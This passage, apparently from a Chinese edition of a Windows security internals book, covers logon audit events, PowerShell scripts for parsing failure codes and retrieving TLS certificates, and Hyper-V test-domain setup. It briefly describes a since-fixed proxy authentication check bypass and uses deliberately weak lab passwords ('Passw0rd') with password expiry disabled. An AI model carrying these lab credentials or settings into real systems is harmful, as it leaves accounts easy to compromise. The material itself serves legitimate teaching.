根本原因在于，SPN 解析 API 在没有显式服务名称时，会把实例名称复制到服务名称字段。例如，`HTTP/proxy.domain.com` 解析后，实例名称和服务名称都可能是 `proxy.domain.com`。如果检查代码错误地只比较某一个字段，就可能在边界输入下产生不一致。该问题后来与 CVE-2020-17162 相关的修复一并处理；Project Zero 将该绕过记录为已修复。它说明安全检查必须对规范化后的结构化 SPN 进行比较，而不能对字符串做局部匹配。

微软还曾建议，在不需要低盒 HTTP 代理自动身份验证时，将 `AllowUnprivilegedProxyAuth` DWORD 设置为 `0`：`HKEY_LOCAL_MACHINE\System\CurrentControlSet\Control\Lsa`。这是针对相关旧版行为的缓解设置，不应替代安装适用的 Windows 安全更新，也不应被视为所有版本上通用的代理安全策略。部署时应以目标 Windows 版本的最新 Microsoft 指南为准。

### 身份验证审计事件日志

本章最后介绍交互式身份验证与网络身份验证过程中生成的审计数据。在监控企业网络时，管理员可能需要了解哪些用户曾尝试向 Windows 系统进行身份验证。通过分析审计日志，可以识别用户在特定计算机上的身份验证尝试，并区分成功与失败的记录。

身份验证审计记录与第 9 章介绍的对象访问审计事件一样，都保存在 Windows 安全事件日志中。可以使用相同的日志查询方式，根据事件 ID 筛选需要分析的记录。下面列出几种重要的身份验证审计事件：

| 事件 ID | 含义 |
| --- | --- |
| 4624 | 账户成功登录。 |
| 4625 | 账户登录失败。 |
| 4634 | 账户注销。 |

下面来看这些事件记录了哪些信息。代码清单 15-23 首先查询安全事件日志中的成功登录事件（事件 ID 4624）。请以管理员身份运行该命令。




```
PS> Get-WinEvent -FilterHashtable @{logname='Security';id=@(4624)} |
Select-Object -ExpandProperty Message
An account was successfully logged on.

Subject:
        Security ID:            S-1-5-18
        Account Name:           GRAPHITE$
        Account Domain:         MINERAL
        Logon ID:               0x3E7

Logon Information:
        Logon Type:             2
        Restricted Admin Mode:  No
        Virtual Account:        No
        Elevated Token:         Yes

Impersonation Level:            Impersonation

New Logon:
        Security ID:            S-1-5-21-1195776225-522706947-2538775957-1110
        Account Name:           alice
        Account Domain:         MINERAL
        Logon ID:               0x15CB183
        Linked Logon ID:        0x15CB1B6
        Network Account Name:   -
        Network Account Domain: -
        Logon GUID:             {d406e311-85e0-3932-dff5-99bf5d834535}

Process Information:
        Process ID:             0x630
        Process Name:           C:\Windows\System32\winlogon.exe

Network Information:
        Workstation Name:       GRAPHITE
        Source Network Address: 127.0.0.1
        Source Port:            0

Detailed Authentication Information:
        Logon Process:            User32
        Authentication Package:   Negotiate
        Transited Services:       -
        Package Name (NTLM only): -
        Key Length:               0
```


*代码清单 15-23：成功交互式身份验证的事件日志*

代码清单展示了一条成功身份验证的事件记录。对于经常使用的系统，日志中可能包含大量此类事件，这里只选择其中一条进行分析。

事件记录包含多种信息，但并非每个字段都适用于所有登录类型。`Subject` 描述发起或代表登录请求的安全主体；在交互式身份验证场景中，它可能是 SYSTEM 等特权账户。`New Logon` 则描述成功创建的目标登录会话。接下来的登录信息（Logon Information）包含登录类型：数值 2 表示交互式登录，3 表示网络登录，4 表示批处理登录，5 表示服务登录，10 表示远程交互式登录。该部分还会指出是否使用了受限管理模式（Restricted Admin Mode），以及对应的令牌是否已提升权限。随后，记录会列出令牌的模拟级别（Impersonation Level）。

下一部分记录身份验证成功后创建的登录会话信息，包括用户的 SID、账户名称及所属域。由于本例是一次具有提升权限的交互式身份验证，因此可以看到两个登录 ID：一个标识当前登录会话，另一个标识 UAC 创建的、与其关联的未提升权限登录会话。

接下来是与该登录请求关联的进程信息。在本例中，进程为 `winlogon.exe`，它触发了这次交互式登录。该字段不应在所有事件中都被理解为直接调用 `LsaLogonUser` 的进程，因为不同登录类型可能经过不同的服务和安全包路径。最后两个部分分别记录网络信息和其他身份验证细节。详细身份验证信息（Detailed Authentication Information）中还包含所使用的安全包。本例使用的是 Negotiate，由它选择合适的身份验证协议。

无论是通过 `LsaLogonUser` 进行身份验证，还是通过网络协议进行身份验证，都可能生成同类型的事件记录。例如，使用 NTLM 进行网络身份验证时，详细身份验证信息部分可能包含代码清单 15-24 所示的内容。




```
Detailed Authentication Information:
  Logon Process:             NtLmSsp
  Authentication Package:    NTLM
  Transited Services:        -
  Package Name (NTLM only):  NTLM V2
  Key Length:                128
```


*代码清单 15-24：成功的 NTLM 网络身份验证详细信息*

下面来看一次身份验证失败的事件。代码清单 15-25 以管理员身份查询事件 ID 为 4625 的记录。




```
PS> Get-WinEvent -FilterHashtable @{logname='Security';id=@(4625)} |
Select-Object -ExpandProperty Message
An account failed to log on.
--snip--
Account For Which Logon Failed:
    Security ID:        S-1-0-0
    Account Name:       alice
    Account Domain:     MINERAL

Failure Information:
    Failure Reason:     Unknown user name or bad password.
    Status:             0xC000006D
    Sub Status:         0xC000006A
--snip--
```


*代码清单 15-25：身份验证失败的事件日志*

输出中只展示了一条事件记录。由于其中许多字段与成功身份验证的事件记录相同，此处省略了两类记录共有的部分。

第一部分记录身份验证失败时所提供的用户账户信息。这里的 SID 不一定是有效的用户标识，例如本例中的 SID 并不对应 `alice` 用户。接下来的失败信息（Failure Information）提供了更具体的原因，包括错误的文本说明以及 NT 状态代码。本例的状态代码是 `STATUS_LOGON_FAILURE`。子状态代码（Sub Status）进一步说明了失败原因：这里是 `STATUS_WRONG_PASSWORD`，表示未提供正确的密码。其他可能出现的子状态代码还有 `STATUS_NO_SUCH_USER`（用户不存在）和 `STATUS_ACCOUNT_DISABLED`（账户已被禁用）。

最后来看注销事件。登录会话被删除时，系统会生成这类事件。通常，当不再有任何令牌对象引用该登录会话时，会话就会被删除。请以管理员身份运行代码清单 15-26 中的命令。




```
PS> Get-WinEvent -FilterHashtable @{logname='Security';id=@(4634)} |
Select-Object -ExpandProperty Message
An account was logged off.

Subject:
    Security ID:    S-1-5-21-1195776225-522706947-2538775957-1110
    Account Name:   alice
    Account Domain: MINERAL
    Logon ID:       0x15CB183

Logon Type:        2
```


*代码清单 15-26：账户注销的事件日志*

注销事件的记录比身份验证成功或失败的记录简单得多，主要包含账户主体信息（例如用户名和域）以及登录类型。要将成功登录事件与对应的注销事件关联起来，可以比较记录中的登录 ID。

### 工作示例

最后，让我们通过一些使用本章所学命令的工作示例来结束。

#### 识别身份验证失败的原因

我在前一节中提到，当身份验证过程失败时，事件日志中会显示两个状态代码：主状态，通常是STATUS_LOGON_FAILURE，以及子状态，如STATUS_WRONG_PASSWORD。不幸的是，事件日志只自动将主状态代码转换为字符串，然后通常生成一条通用的“用户名或密码不正确”的消息，这对诊断身份验证失败帮助不大。让我们编写一个快速脚本来分析事件日志记录，并自动将子状态代码转换为消息。

我们必须解决的第一个直接问题是如何从事件日志记录中获取子状态代码。你可以尝试手动从文本消息中解析它。然而，不同语言的消息会有所不同，你可能无法依赖诸如SubStatus这样的文本字符串的存在。不过，事件日志记录确实将其所有重要信息作为单独的属性存储，你可以通过事件日志记录对象上的Properties属性查询这些属性。代码清单 15-27显示了此类查询生成的输出。




```
PS> $record = Get-WinEvent -FilterHashtable @{logname='Security';id=@(4634)} | Select -First 1
PS> $record.Properties
Value
-----
S-1-5-21-1195776225-522706947-2538775957-1110
alice
MINERAL
--snip--
```


*代码清单 15-27：显示事件日志记录属性*

不幸的是，属性列表只包含值，没有属性名称的指示。我们想要名为SubStatus的属性，它可能总是在属性列表中的相同索引位置，但无法保证总是如此。因此，要获取此信息，我们必须手动检查存储事件日志属性的XML。我们可以通过记录上的ToXml方法请求此信息。代码清单 15-28展示了如何从事件日志记录中提取命名属性。




```
PS> function Get-EventLogProperty {
    [CmdletBinding()]
    param(
        [parameter(Mandatory, Position = 0, ValueFromPipeLine)]
        [System.Diagnostics.Eventing.Reader.EventRecord]$Record
    )

    PROCESS {
      ❶ $xml = [xml]$Record.ToXml()
        $ht = @{
            TimeCreated = $Record.TimeCreated
            Id = $Record.Id
        }
      ❷ foreach($ent in $xml.Event.EventData.data) {
            $ht.Add($ent.Name, $ent."#text")
        }
        [PSCustomObject]$ht
    }
}
PS> Get-EventLogProperty $record
SubjectUserName           : alice
TimeCreated               : 2/24 1:15:06 PM
IpPort                    : -
SubjectLogonId            : 0x54541
KeyLength                 : 0
LogonProcessName          : Advapi
IpAddress                 : -
LmPackageName             : -
TransmittedServices       : -
WorkstationName           : GRAPHITE
SubjectUserSid            : S-1-5-21-1195776225-522706947-2538775957-1110
❸ SubStatus                 : 0xc000006a
AuthenticationPackageName : Negotiate
SubjectDomainName         : MINERAL
ProcessName               : C:\Program Files\PowerShell\7\pwsh.exe
❹ FailureReason             : %%2313
LogonType                 : 3
Id                        : 4625
Status                    : 0xc000006d
TargetUserSid             : S-1-0-0
TargetDomainName          : mineral.local
ProcessId                 : 0xe48
TargetUserName            : alice
```


*代码清单 15-28：提取命名的事件日志记录属性*

我们首先定义Get-EventLogProperty函数，该函数将每条记录转换为一个新对象。我们需要提取事件日志记录的XML，然后将其解析为XML文档❶。EventData XML元素存储属性，因此我们使用PowerShell提供的对象模型提取每个元素，并从属性名称和正文文本构建哈希表❷。然后，我们将哈希表转换为自定义PowerShell对象，以便更容易查询。

在检查新对象的属性时，我们发现SubStatus属性现在很容易访问❸。我们的方法存在一些限制；例如，我们尚未将失败原因从资源标识符转换为字符串❹。然而，我们不需要失败原因，因为如果需要，我们可以从状态代码中获取消息。

现在让我们扩展代码以提取身份验证失败的子状态（代码清单 15-29）。




```
❶ PS> function Get-AuthFailureStatus {
    [CmdletBinding()]
    param(
        [parameter(Mandatory, Position = 0, ValueFromPipeLine)]
        $Record
    )

    PROCESS {
        [PSCustomObject]@{
            TimeCreated = $Record.TimeCreated
            UserName = $Record.TargetUserName
            DomainName = $Record.TargetDomainName
          ❷ SubStatus = (Get-NtStatus -Status $Record.SubStatus).StatusName
        }
    }
}

❸ PS> Get-NtToken -Logon -User $env:USERNAME -Domain $env:USERDOMAIN
-Password "InvalidPassword"
PS> Get-NtToken -Logon -User "NotARealUser" -Domain $env:USERDOMAIN -Password "pwd"
❹ PS> Get-WinEvent -FilterHashtable @{logname='Security';id=@(4625)} |
Select-Object -First 2 | Get-EventLogProperty | Get-AuthFailureStatus
TimeCreated           UserName      DomainName  SubStatus
-----------           --------      ----------  ---------
2/24      1:15:06 PM  alice         MINERAL     STATUS_WRONG_PASSWORD
2/24/     1:14:45 PM  NotARealUser  MINERAL     STATUS_NO_SUCH_USER
```


*代码清单 15-29：解析身份验证失败属性并转换其子状态代码*

我们首先定义一个函数，将记录属性转换为更简单的身份验证失败对象❶。我们只提取时间戳、用户名和域名，然后将SubStatus属性转换为其NT状态名称❷。

然后，我们执行两次失败的身份验证以在事件日志中生成一些条目❸。我们过滤日志以仅返回身份验证失败记录，然后在管道中转换记录❹。在生成的输出中，我们可以看到两个条目。第一个的子状态为STATUS_WRONG_PASSWORD，表明用户有效但密码错误。第二个的子状态为STATUS_NO_SUCH_USER，表明用户不存在。

#### 使用安全通道提取服务器的TLS证书

接下来，让我们通过一个简单示例来了解如何使用安全通道身份验证协议。我们将与一个安全的Web服务器建立TCP连接并提取其服务器证书，然后使用它来检索可能拥有该服务器的组织的详细信息以及证书是否有效。

请注意，获取服务器证书的方法可能比此示例中采用的方法更好。例如，大多数Web浏览器允许你通过浏览到服务器来显示和导出证书。然而，这不会帮助你了解安全通道的工作原理。首先，将代码清单 15-30的内容复制到脚本文件*get_server_cert.ps1*中。




```
❶ param(
    [Parameter(Mandatory, Position = 0)]
    [string]$Hostname,
    [int]$Port = 443
)

$ErrorActionPreference = "Stop"

❷ function Get-SocketClient {
    param(
        [Parameter(Mandatory)]
        $Socket
    )

    $Socket.ReceiveTimeout = 1000
    $Socket.Client.NoDelay = $true
    $stream = $Socket.GetStream()
    return @{
        Reader = [System.IO.BinaryReader]::new($stream)
        Writer = [System.IO.BinaryWriter]::new($stream)
    }
}

❸ function Read-TlsRecordToken {
    param(
        [Parameter(Mandatory)]
        $Client
    )
    $reader = $Client.Reader
    $header = $reader.ReadBytes(5)
    $length = ([int]$header[3] -shl 8) -bor ($header[4])
    $data = @()
  ❹ while($length -gt 0) {
        $next = $reader.ReadBytes($length)
        if ($next.Length -eq 0) {
            throw "End of stream."
        }
        $data += $next
        $length -= $next.Length
    }

    Get-LsaAuthToken -Token ($header+$data)
}

❺ Use-NtObject($socket = [System.Net.Sockets.TcpClient]::new($Hostname, $Port)) {
    $tcp_client = Get-SocketClient $socket

  ❻ $credout = New-LsaCredentialHandle -Package "Schannel" -UseFlag Outbound
    $client = New-LsaClientContext -CredHandle $credout -Target $Hostname
-RequestAttribute ManualCredValidation

  ❼ while(!(Test-LsaContext -Context $client)) {
      ❽ if ($client.Token.Length -gt 0) {
            $tcp_client.Writer.Write($client.Token.ToArray())
        }

      ❾ $record = Read-TlsRecordToken -Client $tcp_client
        Update-LsaClientContext -Client $client -Token $record
    }

  ❿ $client.RemoteCertificate
}
```

*代码清单 15-30：用于读取 TLS 服务器证书的脚本*

我们首先定义几个参数，用于指定服务器的主机名和可选的 TCP 端口❶。HTTPS 使用众所周知的端口 443；然而，TLS 并不仅限于该端口，因此如果您想针对不同的服务，可以更改此端口。

接着，我们定义了几个函数。第一个函数 `Get-SocketClient` 将 TCP 客户端对象转换为 `BinaryReader` 和 `BinaryWriter`❷。TLS 协议具有相对简单的二进制记录结构，因此使用这些类可以更轻松地解析网络流量。

第二个函数 `Read-TlsRecordToken` 从服务器读取单个 TLS 记录，并将其作为身份验证令牌返回❸。我们首先从记录中读取 5 字节的头部，提取数据的长度，然后从流中读取数据。由于 TCP 是流式协议，无法保证所有所需数据在一次读取中全部返回，因此您必须循环执行读取，直到接收到所需的所有数据❹。

现在进入脚本的主体部分。我们首先通过脚本参数提供的主机名和 TCP 端口建立 TCP 连接❺。然后，将套接字转换为读取器和写入器对象。接下来，我们创建 Schannel 凭据和客户端上下文❻，将客户端上下文的目标设置为主机名，并启用手动凭据验证，因为在此示例中我们并不关心服务器证书是否有效。

现在，我们可以循环，直到客户端上下文完成身份验证❼。如果有令牌要发送到服务器，我们将其转换为字节并写入 TCP 套接字❽。正如我们之前所见，TLS 客户端和服务器可以生成多个 TLS 记录，上下文必须在生成新令牌之前处理这些记录。

一旦我们发送了客户端身份验证令牌，就可以从服务器读取下一个 TLS 记录并更新客户端❾。此循环将持续进行，直到身份验证成功完成或异常停止脚本。最后，我们可以从脚本返回服务器的证书❿。

代码清单 15-31 展示了如何使用我们编写的脚本。




```
PS> $cert = .\get_server_cert.ps1 -Hostname www.microsoft.com
PS> $cert
Thumbprint                                Subject
----------                                -------
9B2B8AE65169AA477C5783D6480F296EF48CF14D  CN=www.microsoft.com,...

PS> $cert | Export-Certificate -FilePath output.cer
    Directory: C:\demo
Mode               LastWriteTime           Length Name
----               -------------           ------ ----
-a----             02-21   17:10           2173   output.cer
```


*代码清单 15-31：获取* www.microsoft.com *的服务器证书并将其导出到文件*

您通过提供服务器的主机名来调用脚本。可选地，您可以指定 TCP 端口，但在本例中，我们使用端口 443，即众所周知的 HTTPS，这也是脚本的默认端口。返回的证书是一个对象，您可以使用 PowerShell 进行检查。您还可以使用 `Export-Certificate` 命令将证书导出到文件。

### 总结

本章首先介绍了 `SecBuffer` 与 `SecBufferDesc`，说明 SSPI 如何通过安全缓冲区传递认证令牌、应用数据、通道绑定以及签名/密封所需的输入输出。随后，我们分析了 Negotiate/SPNEGO 的机制选择：客户端提供机制列表和乐观令牌，服务端返回实际选择的机制；Windows 通常优先使用 Kerberos，但目标名称信息不足或 Kerberos 不可用时可能选择 NTLM。机制列表的顺序、`supportedMech` 和 `mechListMIC` 共同构成协商过程的一部分。

接下来，我们介绍 Schannel 如何通过 SSPI 建立 TLS 安全上下文，并区分 TLS 证书链验证与应用层的身份映射和授权。CredSSP 则通过 TLS 和 SPNEGO 建立受保护的认证通道，但它会把用户完整凭据委派给目标服务器；这能解决远程会话的双跳问题，也意味着目标主机必须被视为可信的凭据接收方。Remote Credential Guard 与 Restricted Admin 都避免把用户可复用凭据交给远程主机，但前者保留会话期间的 Kerberos SSO，后者使用远程主机自己的计算机身份。

本章还讨论了凭据管理器、匿名会话、Identification 级别令牌，以及 AppContainer/LowBox 网络认证的限制。企业认证能力、已批准代理和显式凭据分别对应不同的授权路径；历史上的代理检查绕过已通过 Windows 安全更新修复，不能作为当前系统的通用绕过方法。最后，我们分析了 4624、4625 和 4634 等安全审计事件，并通过 XML 属性解析示例提取失败子状态，帮助区分错误密码、未知账户等登录失败原因。

### 结语

在结束这最后一章之际，我希望您能将所学到的Windows安全内部机制知识应用到自己的实践中。我已详细涵盖了许多领域，从安全参考监视器(Security Reference Monitor, SRM)和令牌到访问检查和认证，并提供了示例来演示重要主题。

然而，我未能提供脚本来演示我们讨论过的所有功能组合。因此，建议您查阅NtObjectManager模块中各种命令的帮助功能，并尝试使用它们。如果您在Windows虚拟机上进行测试，几乎不会造成什么损害。（实际上，如果在实验过程中系统出现蓝屏死机，深入探究原因可能是个好主意，因为您可能发现了安全漏洞。）

本章之后附有一些参考资料：附录A 包含设置域网络进行测试的指南，附录B 包含SDDL别名列表。

## A. 构建用于测试的Windows域网络

本书多个章节提及了一个可用于测试目的的Windows域网络。虽然您无需搭建这样的网络即可跟随章节内容，但您可以使用它来运行示例，然后修改提供的命令以观察不同的结果。如果您手头没有合适的Windows域网络用于测试，本附录将指导您通过虚拟机搭建一个。

在虚拟机中运行Windows具有诸多优势。首先，它让您能够完全灵活地配置（或错误配置）Windows，而不会危及日常安装的安全性。虚拟化平台通常允许您对虚拟机进行快照，以便在出现问题时回滚到已知的良好状态。您还可以隔离网络流量，防止其影响同一网络上的其他系统。最后，您可以使用虚拟机在非Windows环境中运行Windows。

域配置步骤尽可能使用PowerShell。请注意，除非另有说明，您必须以管理员用户身份运行所有这些PowerShell命令。

### 域网络

图 A-1 是我们将要构建的网络示意图。有关域网络结构的更多信息，请参阅第10章。

![img](./image/03.PART%20III%20THE%20LOCAL%20SECURITY%20AUTHORITY%20AND%20AUTHENTICATION/FigureA-1.webp)

图 A-1：域网络配置

该网络包含一个由三个域组成的林。林的根 DNS 名称为 *mineral.local*，其两个子域分别为 *engineering.mineral.local* 和 *sales.mineral.local*。要创建一个用于测试的最小功能域，您只需 *PRIMARYDC*（根域控制器）和 *GRAPHITE*（加入域的工作站）。虚线内的任何内容均为可选。接下来的章节将向您展示如何设置域网络，并为每个要包含的 Windows 系统配置虚拟机。

### 安装与配置 Windows Hyper-V

我们将使用 Hyper-V 来搭建 Windows 域网络，这是随 64 位版本的 Windows 专业版、企业版和教育版免费提供的虚拟化软件。如果您未运行 Windows 或不想使用 Hyper-V，另一个不错的免费选择是 Oracle 的 VirtualBox（*[https://www.virtualbox.org](https://www.virtualbox.org/)*）。

要安装 Hyper-V 及其工具，请以管理员身份启动 PowerShell 控制台并运行以下命令。安装后请务必重启系统：


```
PS> Enable-WindowsOptionalFeature -Online -FeatureName Microsoft-Hyper-V -All
```


下一步是为虚拟机配置一个新网络，如 Listing A-1 所示。这会创建一个由主机和虚拟机共享的内部虚拟网络，便于控制实验网络。注意：内部交换机本身并不是物理隔离网络；后续的 `New-NetNat` 还会允许虚拟机通过主机进行出站 Internet 访问。它不会自动把外部网络的入站连接转发到虚拟机，但虚拟机仍可能访问外部服务。如果需要完全离线的实验环境，请不要创建 NAT，并且不要配置默认网关。




```
PS> New-VMSwitch -Name "Domain Network" -SwitchType Internal
PS> $index = (Get-NetAdapter |
Where-Object Name -Match "Domain Network").ifIndex
PS> New-NetIPAddress -IPAddress 192.168.99.1 -PrefixLength 24
-InterfaceIndex $index
PS> New-NetNat -Name DomNAT -InternalIPInterfaceAddressPrefix 192.168.99.0/24
```


*Listing A-1: 创建新的虚拟机网络交换机*

我们首先使用 `New-VMSwitch` 命令为域网络创建一个新交换机，此操作仅需在初始配置过程中执行一次。我们将交换机命名为“Domain Network”，并将其类型设置为 `Internal`，这意味着它是一个可以与虚拟机主机通信的虚拟网络。

接下来，我们需要为交换机创建的虚拟网络适配器分配一个 IP 地址。`Get-NetAdapter` 命令会列出所有网络适配器，并找到我们域网络适配器的唯一索引号。然后，我们将 IP 地址 192.168.99.1 分配给该适配器，子网前缀长度为 24 位（更常见的表示形式为子网掩码 255.255.255.0）。您可以根据需要设置任意 IP 地址，但请注意，如果更改地址，您还需要在本附录的其余部分中同步更新。

最后一步是使用 `New-NetNat` 命令为 IP 地址设置*网络地址转换（NAT）*。这将允许网络上的计算机通过将其默认网关设置为适配器的 IP 地址（本例中为 192.168.99.1）来访问互联网。

> 注意
>
> *此配置未设置动态主机配置协议（DHCP）服务器来自动为网络上的计算机分配 IP 地址。由于网络规模较小，我们将随着配置过程手动为计算机静态分配 IP 地址。*

### 创建虚拟机

表 A-1 列出了我们将要设置的虚拟机，以及各自的操作系统类型和 IP 地址。我将逐步介绍 *PRIMARYDC*、*GRAPHITE* 以及可选的 *SALESDC* 虚拟机的设置过程。表中其他虚拟机完全可选；如果你想创建它们，可以在设置各虚拟机的章节中，将指定值替换为表中的相应值。

| 虚拟机名称             | 操作系统                           | IP 地址        |
| :--------------------- | :--------------------------------- | :------------- |
| PRIMARYDC              | Windows Server                     | 192.168.99.10  |
| GRAPHITE               | Windows 专业版或企业版             | 192.168.99.50  |
| CINNABAR               | Windows Server                     | 192.168.99.20  |
| SALESDC                | Windows Server                     | 192.168.99.110 |
| GOLD                   | Windows 专业版或企业版             | 192.168.99.150 |
| ENGDC                  | Windows Server                     | 192.168.99.210 |
| STEEL                  | Windows 专业版或企业版             | 192.168.99.220 |

微软提供了 Windows 企业版和 Windows Server 的试用版虚拟机。我建议使用你常用的搜索引擎在微软网站上查找最新链接。对于每台机器，请安装正确的 Windows 版本，然后使用 PowerShell 进行配置。

要使用 Hyper-V 运行 Windows 虚拟机，你需要 Windows 专业版或企业版以及 Windows Server 的安装介质和许可证密钥。获取这些内容的一种常见方式是通过 Microsoft Visual Studio 订阅。我们讨论的主题不会受你使用的 Windows 和 Server 版本影响。

> 注意
>
> *服务器安装包括一个带有 Windows 桌面的长期服务分支，以及一个更新的版本，称为*服务器核心版本*，它只有命令行。由于我们将使用 PowerShell 配置服务器安装，因此任一版本均可。不过，如果你更习惯使用 GUI，请使用带桌面的长期服务分支。*

清单 A-2 定义了我们将用于完成大部分虚拟机设置工作的函数 New-TestVM。




```
PS> function New-TestVM {
    param(
        [Parameter(Mandatory)]
        [string]$VmName,
        [Parameter(Mandatory)]
        [string]$InstallerImage,
        [Parameter(Mandatory)]
        [string]$VmDirectory
    )
  ❶ New-Item -ItemType Directory -Force -Path "$VmDirectory\$VmName" | Out-Null
    New-VM -Name $VmName -MemoryStartupBytes 2GB -Generation 2
-NewVHDPath "$VmDirectory\$VmName\$VmName.vhdx" -NewVHDSizeBytes 80GB
-Path "$VmDirectory" -SwitchName "Domain Network"
  ❷ Set-VM -Name $VmName -ProcessorCount 2 -DynamicMemory
  ❸ Add-VMScsiController -VMName $VmName
    Add-VMDvdDrive -VMName $VmName -ControllerNumber 1 -ControllerLocation 0
-Path $InstallerImage
    $dvd = Get-VMDvdDrive -VMName $VmName
    Set-VMFirmware -VMName $VmName -FirstBootDevice $dvd
}
```


*清单 A-2：定义 New-TestVM 函数*

New-TestVM 函数接收虚拟机名称，以便创建 DVD 映像的安装路径和虚拟机资产的基目录。我们首先确保虚拟机专属目录已经存在，然后调用 `New-VM` 创建虚拟机❶。示例将启动内存设置为 2GB，并创建一个 80GB 的虚拟硬盘；如果使用带桌面的 Server 安装或同时运行多台虚拟机，可以根据主机资源增加启动内存。（如果你愿意，可以增加这些大小。）我们还将默认网络适配器分配给我们之前在清单 A-1中创建的“域网络”交换机。

接下来，我们使用 Set-VM 命令配置一些 New-VM 未公开的虚拟机选项 ❷。我们为虚拟机分配两个 CPU，因为我发现现代版本的 Windows 在只有一个 CPU 的情况下运行会比较吃力。如果你的宿主机有多个 CPU 核心，可以增加 CPU 数量。

我们还启用了动态内存。这允许 Windows 根据需要调整虚拟机的内存使用量。我发现通常服务器安装运行时仅使用约 2GB 内存，但可能会更多，尤其是客户端。动态内存可以根据需要增加或减少分配的内存。

最后，我们在虚拟 SCSI 控制器上设置一个 DVD 驱动器，并将 DVD 映像分配给它 ❸。我们将把它作为主启动驱动器，以便从 DVD 映像安装操作系统。

现在，我们需要使用我们定义的函数创建每台虚拟机，并开始安装过程。

### PRIMARYDC 服务器

*PRIMARYDC* 机器是一台 Windows 服务器，将作为我们林中的根域控制器。在 Listing A-3 中，我们首先以管理员身份创建虚拟机。




```
PS> New-TestVM -VmName "PRIMARYDC" -InstallerImage "C:\iso\server.iso"
-VmDirectory "C:\vms"
PS> vmconnect localhost PRIMARYDC
PS> Start-VM -VmName "PRIMARYDC"
```


*Listing A-3: 创建并启动* PRIMARYDC *虚拟机*

我们从 DVD 镜像文件 *C:\iso\server.iso* 安装 *PRIMARYDC* 虚拟机，并在 *C:\vms* 目录下创建虚拟机。这将在虚拟机目录下为 *PRIMARYDC* 服务器的文件创建一个新子目录，从而让我们能够为每台虚拟机分离资源。接下来，我们启动虚拟机的用户界面，以便与安装过程交互，然后启动虚拟机。

现在您可以与虚拟机交互了，可以按照任何其他 Windows Server 安装的步骤进行安装。我不会为此提供详细说明，因为这主要是选择区域、安装驱动器并遵循默认流程的问题。

在安装过程中被要求设置 *Administrator* 用户密码时，您可以设置任何您喜欢的密码，但在本书中，我假设将其设置为 Passw0rd。由于这是一个弱密码，请不要将这些虚拟机暴露在不受信任用户可访问的网络中。然而，对于测试和演示目的，使用易于记忆的密码通常是个好主意。

一旦您获得了桌面（如果使用长期服务分支版本的服务器）或命令行（如果使用服务器核心版本）的访问权限，就可以完成基本设置。所有后续的 PowerShell 命令都将在虚拟机本身上运行，而不是在主机上。首先启动一个管理员权限的 PowerShell 来运行 Listing A-4 中的命令。




```
PS> $index = (Get-NetAdapter).ifIndex
PS> New-NetIPAddress -InterfaceIndex $index -IPAddress 192.168.99.10
-PrefixLength 24 -DefaultGateway 192.168.99.1
PS> Set-DnsClientServerAddress -InterfaceIndex $index -ServerAddresses 8.8.8.8
```


*Listing A-4: 设置* PRIMARYDC *虚拟机网络*

由于我们之前创建的网络交换机不支持 DHCP，它不会在安装期间自动分配 IP 地址。因此，我们需要使用静态 IP 地址来设置网络。Listing A-4 首先设置网络适配器的 IP 地址；您应该使用 Table A-1 中为您正在配置的虚拟机指定的 IP 地址。DefaultGateway 参数应设置为在 Listing A-1 中在主机上设置的 IP 地址，以便流量能够路由到外部网络。

您还需要为网络适配器指定 DNS 服务器地址。在 Listing A-4 中，我们将其设置为公共 Google DNS 服务器的地址 8.8.8.8。如果您知道您的互联网服务提供商或其他首选 DNS 服务器的 IP 地址，请改用该地址。一旦我们完成域控制器的设置，我们将不再需要此 DNS 服务器，因为域控制器有自己的 DNS 服务器。

现在您应该能够访问外部网络了。此时，如果您不是使用试用版，可能需要激活您的 Windows Server 副本。您还需要确保 Windows 副本是最新的，包括所有安全补丁。虽然网络会在一定程度上将虚拟机与外部网络隔离，但这并不意味着它们不会被攻破，所以最好确保安全。

接下来，使用 Rename-Computer 命令重命名计算机，如 Listing A-5 所示。




```
PS> Rename-Computer -NewName "PRIMARYDC" -Restart
```


*Listing A-5: 重命名计算机*

此名称将在域网络中使用，因此使用易于记忆的名称会有所帮助。如果您愿意，可以将 *PRIMARYDC* 替换为您自己的名称。

重命名计算机后，您需要将服务器配置为 *mineral.local* 域的域控制器。以管理员身份登录服务器，并运行 Listing A-6 中的命令。




```
PS> Install-WindowsFeature AD-Domain-Services
PS> Install-ADDSForest -DomainName mineral.local -DomainNetbiosName MINERAL
-InstallDns -Force
SafeModeAdministratorPassword: ********
Confirm SafeModeAdministratorPassword: ********
```


*Listing A-6: 安装并配置 Active Directory 域服务*

首先，我们安装 AD-Domain-Services 功能。此功能会安装 Active Directory 服务器及相关服务，使服务器能够作为域控制器运行。接下来，我们运行 `Install-ADDSForest` 命令来设置林并创建根域。我们指定域的 DNS 名称，此处为 *mineral.local*。同时，我们指定域的简单名称为 *MINERAL*，并请求安装本地 DNS 服务器。Active Directory 在没有 DNS 服务器的情况下无法工作，而由于这是一个隔离网络，因此在域控制器服务器上运行 DNS 服务器是合理的。

在设置林时，系统会要求您指定一个安全模式管理员密码。此密码允许您恢复 Active Directory 数据库。在如此小规模的非生产域中，您不太可能需要此功能，但仍应指定一个您能记住的密码。安装过程中可能会出现一些警告；您可以安全地忽略这些警告。命令完成后，服务器将自动重启。

重启完成后，您应重新对服务器进行身份验证，但请确保使用用户名 *MINERAL\Administrator*，以便使用域管理员账户。域管理员的密码应与您最初安装服务器时配置的密码相同。域 DNS 服务已在本机安装后，应将服务器自己的静态地址设为 DNS 客户端首选服务器，而不是继续把公共 DNS 服务器作为域控制器的 DNS 客户端。运行以下命令，然后启动 PowerShell 实例并继续 Listing A-7 的用户设置：

~~~
PS> $index = (Get-NetAdapter | Where-Object Status -eq 'Up').ifIndex
PS> Set-DnsClientServerAddress -InterfaceIndex $index -ServerAddresses 192.168.99.10
~~~




```
❶ PS> Set-ADDefaultDomainPasswordPolicy -Identity mineral.local 
-MaxPasswordAge 0
❷ PS> $pwd = ConvertTo-SecureString -String "Passw0rd1" -AsPlainText -Force
PS> New-ADUser -Name alice -SamAccountName alice -UserPrincipalName alice@mineral.local
-Country US -AccountPassword $pwd -GivenName "Alice" -Surname "Bombas" -DisplayName "Alice Bombas" -Enabled $true
PS> $pwd = ConvertTo-SecureString -String "Passw0rd2" -AsPlainText -Force
PS> New-ADUser -Name bob -SamAccountName bob -UserPrincipalName bob@mineral.local
-Country JP -AccountPassword $pwd -GivenName "Bob" -Surname "Cordite" -DisplayName "Bob Cordite" -Enabled $true

❸ PS> New-ADGroup -Name 'Local Resource' -GroupScope DomainLocal
